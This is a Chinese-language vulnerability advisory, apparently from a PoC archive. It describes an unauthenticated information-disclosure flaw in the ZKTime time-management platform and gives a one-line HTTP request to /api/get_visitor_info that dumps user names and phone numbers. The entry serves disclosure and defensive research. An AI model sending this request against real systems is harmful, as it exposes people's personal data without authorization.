---
title: ZKTime 时间精细化管理平台 /api/get_visitor_info 信息泄露漏洞
cve: ''
severity: 中危
type: 信息泄露,HW-2023,HW-2025
vendor: ''
product: ZKTime
published: '2025-07-24'
poc: Public
language: http
source: https://gobysec.net/updates#ZKTime
biupoc_url: https://poc.biu.life/ti/vm3zAwMCl7ZsyyE6cHocXnjRTyCBQqJhK8TdaZn_4krv7S1phNd-hOZ2mQV_VuHuNEnI0T14w-_HQyAlxbo8RKYcmb6WlMqkw5F-bK90t8ooyJ9Q4ScsPY0IO23pyA3rcSSk5kmE
references:
- https://nosec.org/m/share/5904.html
- https://github.com/LJY00008888/-POC
- https://www.tutusec.com/category/%E6%BC%8F%E6%B4%9E%E6%83%85%E6%8A%A5?orderby=like
- https://www.tutusec.com/topics/2025%E7%89%B9%E6%AE%8A%E6%B4%BB%E5%8A%A8%E6%83%85%E6%8A%A5/page/2?orderby=like
---

# ZKTime 时间精细化管理平台 /api/get_visitor_info 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/vm3zAwMCl7ZsyyE6cHocXnjRTyCBQqJhK8TdaZn_4krv7S1phNd-hOZ2mQV_VuHuNEnI0T14w-_HQyAlxbo8RKYcmb6WlMqkw5F-bK90t8ooyJ9Q4ScsPY0IO23pyA3rcSSk5kmE) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：信息泄露,HW-2023,HW-2025
- **影响产品**：ZKTime
- **收录日期**：2025-07-24
- **PoC 状态**：Public

## 描述

ZKTime 时间精细化管理平台以时间管理作为专业管理方向，环绕六大维度，结合时间、计算、存储三大互联网应用核心要素，以多模态BioCV、物联感知技术和连接能力融入软硬件，为企业带来高安全、实人化、高效率、智慧规范的全新的组织运营管控体验，三者结合提高平台的企业管理实力，最终实现企业/单位的精细化运营管理。攻击者通过构造特殊URL地址，读取用户姓名（ENAME）、手机号码（Mobile、Tele）并显示，导致用户敏感信息泄露。

## PoC

```http
GET /api/get_visitor_info?table=userinfo HTTP/1.1
```

独立文件：[`pocs/2025/2025_zktime-时间精细化管理平台-api-get-visitor-info-信息泄露漏洞.http`](../../pocs/2025/2025_zktime-时间精细化管理平台-api-get-visitor-info-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#ZKTime
- https://nosec.org/m/share/5904.html
- https://github.com/LJY00008888/-POC
- https://www.tutusec.com/category/%E6%BC%8F%E6%B4%9E%E6%83%85%E6%8A%A5?orderby=like
- https://www.tutusec.com/topics/2025%E7%89%B9%E6%AE%8A%E6%B4%BB%E5%8A%A8%E6%83%85%E6%8A%A5/page/2?orderby=like
